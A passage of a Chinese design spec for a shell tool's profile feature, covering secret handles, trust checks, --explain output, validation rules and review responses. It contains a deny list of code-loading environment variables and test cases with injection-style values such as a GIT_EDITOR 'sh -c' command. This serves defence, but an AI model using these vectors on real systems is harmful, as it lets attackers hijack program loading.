| 句柄命名空间 | `secret://<store>/<path>`；MVP 只定义一个内置 store：`ci`（用户级）。`<path>` 段 `[a-z0-9._/-]+` |
| MVP 后备存储 | **三端 OS keychain**：macOS Keychain、Windows Credential Manager、Linux Secret Service（均有原生 API，符合硬约束） |
| Linux 降级 | 无 Secret Service（无 DBus，如容器/CI）时降级到 `<data-dir>/secrets.toml`（`chmod 600`）并给 **warning** `W_SECRET_STORE_DEGRADED` |
| 授权 | 读取 `secret://ci/<path>` 是具名能力 `cap secret.read ci/<path>`，走 C-X1 两阶段求值；profile 本身不授予它——授予在用户/管理策略 |
| 缺失 | 句柄指向不存在的条目 ⇒ `E_SECRET_NOT_FOUND`，fix：「写入 keychain 或移除该 env 条目」 |
| 轮换 | 句柄是内容，值轮换不影响 profile hash |
| 快照 / replay | 以句柄形式序列化，重放时重新解析（C-A6 + C-X5） |

**替代方案记录：** 若 OS keychain 实现在 MVP 不可行，MVP 的 `[env]` 拒绝 `secret://`（`E_PROFILE_SECRET_UNAVAILABLE`）并把句柄整体推 v2——此时 B1 的问题随之缩小。本文选择前者：没有秘密句柄，profile 对 CI/发布场景不可用。

---

## 10. 命令默认参数与工具断言

### 10.1 三层默认值与 `profile_overridable`（维持）

| 层 | 例子 | 来源 |
|---|---|---|
| T1 schema 默认 | `--limit` 默认 100 | 命令签名（C-D4） |
| T2 profile 默认 | `[defaults.get] limit = 50` | profile 文件 |
| T3 显式参数 | `--limit 100` | 调用者 |

优先级 T3 > T2 > T1。T2 只能覆盖 `describe <cmd> --format json` 中 `profile_overridable: true` 的参数；默认 `false`。固定 `false`：安全闸门类（`--dry-run`/`--commit`/`--trusted`）、`--assume-idempotent`、`--format`、`--at`/`--seed`、所有 `repeatable` 参数。违反 ⇒ `E_PROFILE_PARAM_LOCKED`。未知 flag ⇒ `E_PROFILE_UNKNOWN_FLAG` + 编辑距离候选。**[v2 修订 · m7]** `[defaults.<cmd>]` 只引用主语言命令签名；`--compat` 入口下不生效。

**可见性：** envelope 带 `profile_applied.defaults: ["get.limit"]`；`--explain.overrides[]` 列 T3 覆盖 T2。

### 10.2 工具断言与探测时机 [v2 修订 · M3]

`[tools.<name>]`：`version`（semver 约束）、`required`（bool，默认 true）。

| 路径 | 探测 |
|---|---|
| `profile check` / `--explain` / `profile trust` | **完整探测**：`command.exists()` + `--version` 子进程；结果写 `<data-dir>/tool-probe.toml`：`{name, resolved_path, version, probed_at, mtime_of_resolved}` |
| `run` | **只 `command.exists()`**（PATH 查找，无子进程）+ 读缓存；缓存命中且解析路径 mtime 未变 ⇒ 直接断言；无缓存或 mtime 变 ⇒ 只断言存在性，**不阻塞运行**，`--explain`/trace 标 `tools.<name>.probed_at: null` 与 warning `W_TOOL_UNPROBED` |

**理由：** `node --version` ≈ 30–60 ms、`rg --version` ≈ 5–15 ms，每次 run 探测直接吃掉 C-P7「冷启动 p50 < 20 ms」两倍以上，Windows（Defender）更糟。C-P6 的 `command.exists()` 只是 PATH 查找。

不满足 ⇒ 结构化拒绝 `E_PROFILE_TOOL_UNMET` + `fix[]`；不自动安装。

---

## 11. 可重放与 `--explain` / `--trace` 契约

### 11.1 `--explain --format json`（已修正 [v2 修订 · M7/R14/m8]）

```json
{
  "schema": "shell.explain.v2",
  "profile": {
    "name": "release",
    "hash": "sha256:9f3a71c04b8d2e6a…（全长）",
    "source": "file:.shell/profiles/web-tests.toml",
    "chain": ["base-node@sha256:71b0…", "web-tests@sha256:9f3a…", "release@sha256:…"],
    "trust": "user"
  },
  "effective": {
    "argv": ["get", "items", "--limit", "50"],
    "cwd": "workspace:/packages/web",
    "env_diff": {
      "set":   {"NODE_ENV": "production", "CI": "1", "LOG_LEVEL": "warn", "GH_TOKEN": "secret://ci/gh-token"}
    },
    "defaults": {"get": {"limit": 50}},
    "tools":   {"node": ">=20", "rg": "^14"},
    "tools_probe": {"node": {"probed_at": "2026-12-01T22:50:00Z", "version": "20.11"}, "rg": {"probed_at": null}}
  },
  "sources": [
    {"key": "cwd",          "value": "workspace:/packages/web", "source": {"layer": "profile", "path": ".shell/profiles/web-tests.toml", "line": 6, "sha256": "9f3a…"}},
    {"key": "env.NODE_ENV", "value": "production",             "source": {"layer": "profile", "path": ".shell/profiles/web-tests.toml", "line": 9, "sha256": "9f3a…"}},
    {"key": "tools.node",   "value": ">=20",                   "source": {"layer": "extends",  "path": "<config-dir>/profiles/base-node.toml", "line": 4, "sha256": "71b0…"}}
  ],
  "shadowed": [],
  "overrides": [
    {"param": "get.limit", "profile_value": "50", "cli_value": null, "winner": "none"},
    {"env": "CI", "inherited_value": "false", "profile_value": "1", "winner": "profile"}
  ],
  "session": null,
  "secrets_redacted": ["env:GH_TOKEN"],
  "legacy_rc_pointers": {"BASH_ENV": null, "ENV": null, "ZDOTDIR": null, "PROMPT_COMMAND": null, "INPUTRC": null}
}
```

**硬要求：**
1. `env_diff` 只含 `set`（**[v2 修订 · m2] 删除 `unset`**：schema 无 unset 字段，契约不保留无用字段；v2 若增 `[env] X = ""`/`unset` 语义再加回）。值是句柄的原样显示。
2. `overrides` 无条件列出：T3 覆盖 T2；profile 覆盖父进程继承 env（`inherited_value` 若属凭证类名字显示 `"<redacted>"`）；**[v2 修订 · m10]** 带 session 时同时列 `winner: "session"` 的 env 条目。
3. `shadowed` 列 extends 链上被覆盖的全部条目。
4. `source` 为 `"session:<id>"` 时，`session` 段输出 `profile_declared / session_drift / cli_override` 三列。
5. `legacy_rc_pointers` **[v2 修订 · n6]** 扩 `ZDOTDIR` / `PROMPT_COMMAND` / `INPUTRC`（对 `bash`/`zsh` 互操作同样是指针）。
6. `--trace` 与 `--explain` 格式相同、必须一致（C-A4）；trace 追加进 C-X6 审计链。

### 11.2 重放 [v2 修订 · M6/R10]

- **可测范围：无 `--session` 的调用。** 四元组 `(argv, cwd, env_diff, profile_hash)` 充分；`env_diff` 含句柄时重放者重新解析（§9.5 契约保证解析器存在）。
- **带 session 的调用**：`--trace` 输出含 `session_drift`，但 `--replay` 在 v2 快照（v3 §5.2-5）落地前报 `E_REPLAY_SESSION_UNSUPPORTED`。
- `--replay` 时 `H` 不同 ⇒ `E_PROFILE_HASH_MISMATCH`，**[v2 修订 · n5]** `fix[]` 条件渲染：原文件存在 ⇒ 「按原 hash 继续」；否则只列「用新 profile 重建 / `--accept-profile-drift`（审计标记）」。

### 11.3 「profile 已生效」必须在输出中可见（维持）

非 TTY envelope 默认带 `"profile": "web-tests@9f3a71c0"`（hash8）。REPL 渲染 `[web-tests]` 前缀。不提供关闭开关。

### 11.4 审计（C-X6）

每条命令新增 `profile: {name, source, path, sha256(全长), trust}`；事件 `profile_loaded {summary}`、`profile_rejected {reason, key?}`、**`profile_trust_written {path, sha256, approver}` [v2]**。

---

## 12. `profile check` 规则表（零副作用）[v2 修订]

错误结构 C-A1；退出码见 §15。

| 规则 | 级别 | 错误码 | fix 示例 |
|---|---|---|---|
| `schema` 缺失或 ≠ 1 | E | `E_PROFILE_SCHEMA` | 「首行写 `schema = 1`」 |
| 未知键（含 `compat`/`capabilities`/`path`/`alias`/`imports`/`vars`…） | E | `E_PROFILE_UNKNOWN_KEY` | 针对性 |
| 字符串值含 `$NAME`、`${…}`、`{{…}}` | E | `E_PROFILE_INTERPOLATION` | 「profile 无插值」 |
| typed path 语法非法 / `cwd` 非绝对非 `workspace:/` | E | `E_PROFILE_PATH_INVALID` | — |
| `env` 键名非法或大小写冲突 | E | `E_PROFILE_ENV_KEY` | — |
| **`env` 键名在代码加载 / rc 指针 / 锚点类清单** [v2 扩] | E | `E_PROFILE_ENV_RESERVED` | 「该变量控制程序加载代码/配置，不进 profile；需要时由调用方显式 `--env`」 |
| 句柄嵌入字符串 | E | `E_PROFILE_SECRET_HANDLE_EMBEDDED` | 「句柄必须整值」 |
| 秘密模式扫描命中 | E | `E_PROFILE_SECRET_LITERAL` | 「改用 secret:// 句柄」 |
| **凭证类变量名（两根）** [v2 扩] | E | `E_PROFILE_CREDENTIAL_REF` | 「凭证由 `secret://` 条目（非凭证类键名）或能力系统提供」 |
| `extends` 不存在 / 成环 / **深度 > 3** [v2] | E | `E_PROFILE_NOT_FOUND` / `E_PROFILE_EXTENDS_CYCLE` / `E_PROFILE_EXTENDS_DEPTH` | 候选 / 环路径 / 「合并祖先」 |
| 两处同名 | E | `E_PROFILE_NAME_AMBIGUOUS` | 「重命名其一」 |
| `defaults.<cmd>` 不是主语言命令 / flag 不存在 | E | `E_PROFILE_UNKNOWN_CMD` / `E_PROFILE_UNKNOWN_FLAG` | 候选 |
| 参数 `profile_overridable: false` | E | `E_PROFILE_PARAM_LOCKED` | 「`--dry-run` 不可由 profile 设置」 |
| `tools.<name>.version` 非 semver 约束 | E | `E_PROFILE_SEMVER` | — |
| `cwd` / `defaults` / 行为开关类 env 被覆盖 | W（`--strict` E） | `W_PROFILE_SHADOW` | 「删除祖先或叶子的声明」 |
| `check <script> --profile X`：profile 设 cwd 且脚本顶层 `cd` | W | `W_CD_UNDER_PROFILE` | 「`..` 将相对 profile cwd 解析」 |
| **脚本读取 profile 句柄注入的 `$env.X`** [v2] | W | `W_SECRET_READ` | 「不要写入日志；argv 会出现在 `ps`」 |
| **run 路径工具无探测缓存** [v2] | W | `W_TOOL_UNPROBED` | 「运行 `profile check <name>` 以探测」 |
| **运行时**：未信任（含哈希变化）**[v2 合并]** | E | `E_PROFILE_UNTRUSTED`，`data.trusted_hash: null \| "sha256:…"` | 「`profile trust <name>`」+ `data.summary`（含值） |
| **运行时**：项目目录 `profile trust` 无 TTY 无 flag | E | `E_PROFILE_TRUST_REQUIRES_HUMAN` | 「在 TTY 中执行，或 `--i-have-reviewed`（审计记 approver）」 |
| **运行时**：`--profile` 与 session 绑定冲突 | E | `E_PROFILE_CONFLICT` | 「销毁重建 session 或去掉 --profile」 |
| **运行时**：工具断言不满足（check/explain 路径） | E | `E_PROFILE_TOOL_UNMET` | 「install / relax」 |
| **运行时**：replay hash 不符 | E | `E_PROFILE_HASH_MISMATCH` | 条件渲染（§11.2） |
| **运行时**：带 session 的 `--replay` | E | `E_REPLAY_SESSION_UNSUPPORTED` | 「v2 快照落地前不支持」 |

**[v2 修订 · m1]** `E_PROFILE_UNTRUSTED` 与 `STALE` 合并：两者 fix 相同，差别只在 `data.trusted_hash`；审计事件区分 `never_trusted` / `stale`。

**[v2 修订 · m4]** W 级按码计数：`W_PROFILE_SHADOW`（3 种触发）、`W_CD_UNDER_PROFILE`、`W_SECRET_READ`、`W_TOOL_UNPROBED` = **4 个码**。

**代码加载 / rc 指针 / 锚点类键名清单（§9.3 第一类）**：`PATH`、`PATHEXT`、`BASH_ENV`、`ENV`、`ZDOTDIR`、`INPUTRC`、`PROMPT_COMMAND`、`SHELL`、`LD_*`、`DYLD_*`、`PERL5OPT`、`PERL5LIB`、`RUBYOPT`、`RUBYLIB`、`PYTHONPATH`、`PYTHONSTARTUP`、`PYTHONHOME`、`PYTHONINSPECT`、`NODE_OPTIONS`、`NODE_PATH`、`GIT_EDITOR`、`GIT_SEQUENCE_EDITOR`、`GIT_SSH`、`GIT_SSH_COMMAND`、`GIT_CONFIG_GLOBAL`、`GIT_CONFIG_SYSTEM`、`GIT_CONFIG_COUNT`、`GIT_CONFIG_KEY_*`、`GIT_CONFIG_VALUE_*`、`GIT_ASKPASS`、`SSH_ASKPASS`、`SSH_ASKPASS_REQUIRE`、`EDITOR`、`VISUAL`、`PAGER`、`BROWSER`、`HOME`、`USER`、`LOGNAME`、`TMPDIR`、`TEMP`、`TMP`、`PWD`、`OLDPWD`、`IFS`。清单可由 v4 增补；**它是拒绝清单而非允许列表**，与「黑名单」的区别在于默认拒绝的解释类别是「能改变程序加载什么」。

**性能（C-P7）：** 解析 + 合并 + 哈希校验 5 层以内 p95 ≤ 5 ms（三端各 100 次）；**run 路径不含子进程探测**（§10.2）。缓存 key = 链上各文件 `(path, mtime, size)`，命中后仍校验 sha256（mtime 只跳过读取，不用于信任）。

---

## 13. MVP / v2 / 不做

### 13.1 MVP（profile 最小版）[v2 修订]

| # | 项 |
|---|---|
| 1 | TOML，`schema = 1`；字段 `summary / extends(≤3) / cwd / [env] / [defaults.<cmd>] / [tools.<name>]` |
| 2 | `--profile <name>` 唯一入口；查找 用户目录 → `<锚点>/.shell/profiles/`；**workspace 锚点 = `--workspace` 否则 cwd** |
| 3 | 两根统一哈希信任（规范化 IR sha256，纯文本归一，覆盖闭包，三端同哈希）；`cap profile.trust`；项目目录 trust 需 TTY 或 `--i-have-reviewed` |
| 4 | 三阶段分离；fail-closed `E_PROFILE_UNTRUSTED` + **含值摘要** |
| 5 | `profile new / check / hash / trust / revoke / list / show` |
| 6 | `[env]` 代码加载类拒绝清单 + 凭证名黑名单（两根） |
| 7 | **`secret://` 句柄：解析器契约 + 三端 OS keychain 后备存储 + Linux 降级**；进 `$env` + taint `secret` + 出口脱敏 + `W_SECRET_READ`；`--env` 接受句柄 |
| 8 | `--explain`/`--trace` 契约（§11.1）；envelope `name@hash8`；`legacy_rc_pointers` 扩展 |
| 9 | `describe` 参数 `profile_overridable`；安全闸门固定 `false` |
| 10 | `session create --profile` 绑定；冲突错误；env 三层；带 session 的 `--replay` 拒绝 |
| 11 | 工具断言：check/explain/trust 完整探测 + 缓存；run 只 `command.exists()` |
| 12 | `profile check` 规则表全部 E 级 + 4 个 W 码；审计三事件 |

> **注 [v2 修订 · 评审 §3.1]**：MVP 保留 `extends`（上限 3）与 `[tools]`（run 不探测）。若实现期发现 MVP 面过大，二者推 v2 后方案 C（§2.2）成为可行实现，MVP 可缩为「具名 flag 集 + 哈希信任」。

### 13.2 v2

| 项 |
|---|
| `[tools.<name>] path` + 显式 `tools.X` 调用语法 |
| `--profile-file <path>` |
| 多个 `--profile` |
| `session rebind --profile`；会话快照落地后解除 `E_REPLAY_SESSION_UNSUPPORTED` |
| 能力 `deny/ask` 进 profile（前置 P-1；独立 explain 段与审计） |
| `[env]` 平台分支表 / `env-inherit:NAME`（附 R-P1 解析规则） |
| `--at`/`--seed` 的 profile 化 |
| repeatable 参数合并语义 `overrides.merge[]` |
| 信任过期 / `--prune` / 公钥签名信任 |
| 远程 `include` 须 `<url>#<integrity-hash>`，存 CAS；默认关 |
| `secret://` 更多 store（项目级、团队级）；句柄类型化表 `{ secret = "…" }` 评估（§4.1） |
| `[env] unset` 语义（若需） |
| replay log 中 profile_hash 落盘（与 v3 §5.2-5 同期） |

### 13.3 不做（永不做）[v2 修订：11 条]

| 不做项 | 理由 |
|---|---|
| 任何自动发现 / 自动加载 | I1；BASH_ENV / direnv / zsh 反面教材 |
| **按调用类型决定加载哪些文件**（含「REPL 默认 profile」存储）[v2 · m6] | t3 0-vs-33 的结构根源；REPL 与 `-c` 同一套规则（§2.4）。REPL 用户想要默认 profile 就在启动时显式 `--profile repl`，`repl` 是普通用户目录 profile |
| 通过继承环境变量选择 profile | 亲手造出 `BASH_ENV` |
| PATH 任何形式修改 | D1 |
| 别名 / 函数 / wrapper / 命令名映射 / 外部程序默认参数 | C-S2/C-S8/SEC-04 |
| 能力 `allow`（任何层级）与审批模式切换 | P-1 |
| 解析期开关 | C-S2 |
| 脚本片段 / `source` / 启动钩子 / `imports` | I1、C-S7 |
| 语言变量初值 | D10 |
| 用本语言写配置 / 远程无哈希 include | 配置是数据 |
| 关闭来源追踪 / envelope profile 标记 / 出口脱敏的开关 | I3；对照 v3 删除 `check --no-check` |
| 自动安装缺失工具 | 安装有副作用 |

---

## 14. 与 v3 的整合方式 [v2 修订 · M4/M8/n1/n2]

**独立文档 + v4 增量**（维持）。v1「约 400 行」为笔误（实际 650；本版约 690）。

| v4 位置 | 增量 |
|---|---|
| §2.3 C-A2 | 「profile 时以 `(argv, cwd, env_diff, profile_hash)` 四元组为重放单元；可测范围 = 无 session 调用」 |
| §3.5 裁决 | 「profile 与 session：`cli > session drift > profile > extends`；session 可绑定 profile」 |
| §2.4 C-P2 / 验收 5b | **补充 workspace 锚点定义**：`--workspace` 否则 cwd，不向上查找（v3 未定义，本文依赖） |
| §2.3 C-X5 | **补充 `secret://` 解析器契约与三端 OS keychain 后备存储**（v3 未定义，本文依赖；MVP 项） |
| §2.3 C-X1 | **新增具名能力 `cap profile.trust`**（默认 ask，不可从 profile/会话/with-cap 获得） |
| §2.4 C-P8 | **增补退出码 3 = 策略拒绝**（§15；v3 未定义能力拒绝退出码） |
| §5.1 新增第 27 条 | profile 最小版（§13.1 的 12 项），依赖逐项标注：TOML 总线 C-D5 ✓v3 / `check` ✓v3 / `--explain` ✓v3 / C-P6 `command.exists` ✓v3 / **C-X5 存储 ✗本文新增 / workspace 锚点 ✗本文新增 / `cap profile.trust` ✗本文新增** |
| §5.1 第 11 条 | `describe` 参数增 `profile_overridable` |
| §5.1 第 14 条 | `--explain`/`--trace` 增 `profile / sources / shadowed / overrides / secrets_redacted / legacy_rc_pointers`；envelope 带 `profile` |
| §5.1 第 24 条 | `session create --profile`；元数据记 `profile_hash` |
| §5.2 新增第 17 条 | profile v2 项 |
| §5.3 不做清单 | 新增 §13.3 的 **12** 条（含「按调用类型决定加载」） |
| §7 验收 | 新增 25–30 + 9b |
| §10 交付索引 | 新增 PROFILE-SPEC-v2.md 与 14 评审 |

---

## 15. 跨平台注意事项 [v2 修订]

| 项 | 规则 |
|---|---|
| **路径** | typed path（C-P2）；`--explain` 以 logical 形式输出；`workspace:/` = 锚点逻辑根 |
| **哈希归一** | §7.3 **纯文本**：分隔符、`..`、盘符写法；**不折大小写、不解 symlink、不访问 FS**；C-P2 规则 5 的大小写归一只用于鉴权匹配 |
| **链接判定** | §7.1：路径每个组件无任何链接；Windows reparse point（junction/symlink）经 `realpath`，hard link 经 link count；POSIX symlink 经 `lstat`；三端经 C-P5 同族能力查询 |
| **env 键名** | Windows 大小写不敏感 ⇒ profile 内禁止大小写冲突键；POSIX 敏感 ⇒ 同一 profile 三端一致 |
| **PATH** | 不做 |
| **工具探测** | `command.exists()` 按 C-P6；Windows 上 `X.cmd`/`X.bat`/`X.exe` 由运行时统一（PATHEXT 不由 profile 暴露）；版本探测只在非 run 路径 |
| **秘密存储** | macOS Keychain / Windows Credential Manager / Linux Secret Service；Linux 无 DBus 降级 `chmod 600` 文件 + `W_SECRET_STORE_DEGRADED` |
| **目录** | §4.3 三平台表 |
| **秘密注入** | 从 `$env` 继承到子进程 env：POSIX `execve` envp，Windows 环境块；不经 shell 字符串拼接 |
| **退出码 [v2 · m3]** | **2 = 用法/校验错误**（schema、unknown key、interpolation、locked param、ambiguous、cycle、depth…）；**3 = 策略拒绝**（`E_PROFILE_UNTRUSTED`、`E_PROFILE_TRUST_REQUIRES_HUMAN`、`E_PROFILE_CONFLICT`、`E_SECRET_CAP_DENIED`，与 C-X1 能力拒绝共用——**v3 未定义，本文提议并提请 v4 增补 C-P8**）；**127 = 工具不存在 / 1 = 版本不符**（`E_PROFILE_TOOL_UNMET` 按 data 区分）；**0 成功** |

---

## 16. 验收（新增 9b、25–30）[v2 修订]

| # | 验收项 | 对应 |
|---|---|---|
| 9b | **envelope 一致**：`--profile X` 的非 TTY 输出 envelope `profile` 值 = `--explain.profile.hash` 的前 8 位 = `profile list[].hash`；`source`/`trust` 字段在三处同名同值 | §7.4、m8 |
| 25 | **flag 等价（无 session）**：任意 profile（含 `secret://` 句柄），`--explain` 的 `cwd / env_diff.set / defaults` 作为显式 flag 重传，**脚本写向 stdout/stderr 的数据负载**三端逐字节相同；envelope `profile` 字段除外（由 9b 覆盖） | I2、m9 |
| 26 | **默认无 profile**：无 `--profile`、无 session 绑定时，即使锚点下存在 `.shell/profiles/*.toml`，`--explain.effective == built-in`，别名数 0 | I1、§2.5 |
| 27 | **信任 fail-closed**：未信任 profile ⇒ 退出码 3、`E_PROFILE_UNTRUSTED`、`trusted_hash: null`、脚本未执行、`data.summary.env` **含值**；trust 后改一字节 ⇒ `E_PROFILE_UNTRUSTED` 且 `trusted_hash` = 旧 H，零条目生效；项目目录非 TTY `profile trust` ⇒ `E_PROFILE_TRUST_REQUIRES_HUMAN`；`--i-have-reviewed` ⇒ 审计 `approver: "cli"`；无 `cap profile.trust` ⇒ 拒绝 | §7、§8 |
| 28 | **schema 红线**：项目 profile 分别写 `[capabilities] allow`、`alias`、`PATH`、`compat = true`、`[defaults.rm] dry_run = false`、**`GIT_EDITOR = "sh -c '…'"`、`NODE_OPTIONS = "--require …"`** ⇒ 七次 `check` 均退出码 2，`fix[]` 给替代写法；审计 `profile_rejected{key}`；用户目录 profile 写 `*_TOKEN` ⇒ `E_PROFILE_CREDENTIAL_REF` | D1/D4/D8/D12 |
| 29 | **秘密零残留 + 可读**：含字面 `ghp_sentinel_…` ⇒ `E_PROFILE_SECRET_LITERAL`；改为句柄后，脚本 `$env.GH_TOKEN` 读到真值（`curl -H "Bearer $env.GH_TOKEN"` 返回 200），`check` 给 `W_SECRET_READ`；哨兵在 stdout/stderr/trace/审计/快照 `grep` **0 命中**（`--explain` 显示 `secret://ci/gh-token`）；项目 profile 写 `ANTHROPIC_API_KEY = "secret://ci/anthropic"` ⇒ `E_PROFILE_CREDENTIAL_REF`；Linux 无 Secret Service ⇒ `W_SECRET_STORE_DEGRADED` 且值可读 | §9、B1 |
| 30 | **三端同哈希 + session 叠加 + 链接**：等价副本（CRLF/LF × 三路径写法 × **大小写敏感/不敏感卷**）三端 `profile hash` 相同；session 内 `cd /x` + `export CI=true` 后以 `cwd = /y`、`CI = "1"` 的 profile 调用 ⇒ 实际 cwd `/x`、`CI = "true"`，`--explain` 列 `session_drift` 两项（`winner: "session"`）；`--replay` 该调用 ⇒ `E_REPLAY_SESSION_UNSUPPORTED`；`--session A --profile B` ⇒ `E_PROFILE_CONFLICT`；项目 profile 为 junction / hard link ⇒ `profile trust` 拒绝 | §7.3、§2.3、M1/M2/M6/m10 |

性能：解析+合并+哈希 p95 ≤ 5 ms；**run 路径零子进程探测**（三端冷启动 p50 仍 < 20 ms）。

---

## 17. 开放问题（本文不裁决）

1. `profile_overridable` 的声明语法（v3 §5.1-11 签名设计未定）。
2. `.shell/` 目录名与 `<shell>` 产品名占位。
3. 项目目录 profile 的 `--scope project` 创建是否应被 workspace 信任模型额外门控（待 Windows 合格沙箱边界落地后评估）。
4. token 收益实测（t2 附录公式，真实 tokenizer）。
5. **[v2 新]** 句柄类型化表 `{ secret = "ci/gh-token" }` vs URI 字符串（评审 §3.1 Nit 级替代；URI 与 `--env` 同形是 I2 的需要，类型化表在 `--env` 侧需另定 flag 形式）。
6. **[v2 新]** 代码加载类清单的维护流程（谁增补、多久、是否允许管理策略扩清单）。

---

## 18. 一页总结

profile 是**静态意图**，session 是**动态事实**，flag 是**本次意图**：`cli > session drift > profile > extends(≤3)`。profile 是**纯数据**（TOML，`schema = 1`，无插值），只含 `cwd / env / defaults / tools`；别名、函数、脚本、PATH、能力字段、解析期开关、语言变量、**代码加载类 env 键**永不做。它**只显式按名引用**；**两根统一哈希信任**（规范化 IR sha256，纯文本归一，三端同哈希），差别只在确认方式（项目目录需 TTY 或 `--i-have-reviewed`）；信任需 `cap profile.trust`，profile 不能让自己被信任。每个有效值可溯源，被覆盖者可见，无关闭开关；`--explain` 的 `cwd/env/defaults` 可作为 flag 逐字节重放（无 session 范围）。秘密句柄**进 `$env` 带 taint**，出口按标记脱敏，解析器契约补齐三端 keychain。它作为 **v4 §5.1 第 27 条**进入 MVP，三项依赖（C-X5 存储、workspace 锚点、`cap profile.trust`）由本文新增并显式标注。

---

## 19. 评审意见逐条处置表

> 处置：**接受** = 按评审建议落地；**部分接受** = 采纳核心但调整方案；**驳回** = 不采纳并给理由。全部 26 条无跳过；落地位置以 § 标注。

### 19.1 Blocker（2/2 接受）

| # | 意见 | 处置 | 落地 | 理由 |
|---|---|---|---|---|
| **B1** | §9.4 句柄不进 `$env` 击穿 I2 并制造 `Bearer ` 401 静默错误 | **接受（推翻 v1 §9.4）** | §9.4 进 `$env` + taint `secret` + 出口脱敏；`--env` 接受句柄；`W_SECRET_READ`；I2 表述（§0.3）；验收 25/29 | 评审正确：v1 的选择是「不可见却生效」的隐藏状态，且 L2 违规。评审给的替代（保留不进命名空间但排除 I2）明确是更差选择，不取 |
| **B2** | 代码加载型 env 击穿 I1；摘要只列键名；用户目录位置信任零门控 | **接受** | §3.3、§9.3 两类清单、§12 清单全文、§7.1 两根统一哈希、§7.2 摘要显示值、验收 28 | 黑名单类别选错是 v1 的实质漏洞。评审说的是「拒绝列表而非允许列表」——采纳其原话，并补逃生口（cli `--env` 显式传） |

### 19.2 Major（7 接受 / 1 部分接受）

| # | 意见 | 处置 | 落地 | 理由 |
|---|---|---|---|---|
| **M1** | 哈希解 symlink / 按平台折大小写依赖 FS，破坏三端同哈希 | **接受** | §7.3 纯文本归一；§15；验收 30 增大小写卷 | 「卷决定大小写规则」是 v1 没想到的事实，正确 |
| **M2** | 漏 Windows junction / hard link | **接受** | §7.1 链接判定；§15；验收 30 | 三端一致的硬约束下，POSIX 心智模型的 symlink 规则不完整 |
| **M3** | `[tools]` 每次 run 探测撞 C-P7 | **部分接受** | §10.2：run 只 `command.exists()` + 缓存；`[tools]` 保留 MVP | 采纳评审建议 (a)（check/explain/trust 探测 + 缓存），不取 (b) 推 v2：`[tools]` 是 D1 否决 PATH 后「项目工具需求」的唯一 MVP 载体，推 v2 会让 D1 的替代路径在 MVP 为空 |
| **M4** | C-X5 存储依赖未核实 | **接受** | §9.5 解析器契约 + 三端 keychain；§14 依赖逐项标注 | 已检索确认 v3 未定义存储。采纳建议 (a) 补节 |
| **M5** | 自信任升级 | **接受** | §8 `cap profile.trust`；§7.1 项目目录非 TTY 拒绝 / `--i-have-reviewed`；§11.4 `profile_trust_written` | 与 v3 对 `check --no-check` 的处置同构 |
| **M6** | 带 session 时 I2 不可测 | **接受** | I2 可测范围；§11.2 `E_REPLAY_SESSION_UNSUPPORTED`；规则 6 注；验收 30 | 诚实标注范围优于声称成立 |
| **M7** | 示例自相矛盾 | **接受** | §4.2 去 `GH_TOKEN`（改到用户目录 `release.toml`，顺带演示跨根 extends）；§11.1；验收 29 | — |
| **M8** | workspace 根未定义 | **接受** | §4.3 锚点 = `--workspace` 否则 cwd；§14 对验收 5b 的补充 | 已检索确认 v3 未定义。采纳评审的最简定义 |

### 19.3 Minor（8 接受 / 2 部分接受）

| # | 意见 | 处置 | 落地 | 理由 |
|---|---|---|---|---|
| **m1** | UNTRUSTED / STALE 语义重叠 | **接受** | §12 合并，`data.trusted_hash` | D12 自己的原则回灌 |
| **m2** | `env_diff.unset` 无字段 | **接受** | §11.1 删除 | 契约不保留无用字段 |
| **m3** | 退出码 2 误引 C-P8 | **接受** | §15 分类；提议 3 并提请 v4 增补 | v3 C-P8 确无「策略」 |
| **m4** | W 计数 | **接受** | §12 按码计 4 | — |
| **m5** | `extends` 推 v2 | **部分接受** | §5.1 上限 3 升为裁决；§13.1 注记录推 v2 的条件 | 采纳「开放问题升裁决」；不采纳推 v2：t2 的复利论证说明 `extends` 是「声明一次引用多处」的核心，且评审 §3.1 已指出若推 v2 则方案 C 回归——两者取舍留给实现期，本文保留并设上限 |
| **m6** | REPL 默认 profile 重新引入分层 | **接受** | §13.2 删除该项；§13.3 增「按调用类型决定加载」 | 「REPL 层显式设置」确是 rc |
| **m7** | `--compat` 下适用范围 | **接受** | §6 | — |
| **m8** | 可见性界面重叠 | **接受** | §7.4 hash8/全长与来源字段统一；验收 9b | — |
| **m9** | 验收 25 未排除 envelope | **接受** | 验收 25 数据负载 + 9b | — |
| **m10** | env 漂移范围未定义 | **接受** | §2.3 规则 8 env 三层；验收 30 | — |

### 19.4 Nit（6/6 接受）

| # | 处置 | 落地 |
|---|---|---|
| n1 | §14 篇幅改实际值 | §14 |
| n2 | 不做清单统一为 12 条 | §0.2/§13.3/§14 |
| n3 | D7 措辞「MVP 不做；v2 若开放须…」 | §3 |
| n4 | §4.2 示例注释直接给错误码 | §4.2 |
| n5 | `--replay` fix 条件渲染 | §11.2 |
| n6 | `legacy_rc_pointers` 扩展 | §11.1 |

### 19.5 评审 §3.1 被忽略的替代方案

| 替代 | 处置 |
|---|---|
| harness 侧预设 | **接受分工**：§1.3 |
| 句柄类型化表 | **记录为开放问题 5**：URI 与 `--env` 同形是 I2 需要 |
| 方案 C 作为实现 | **记录**：§2.2 注 + §13.1 注 |
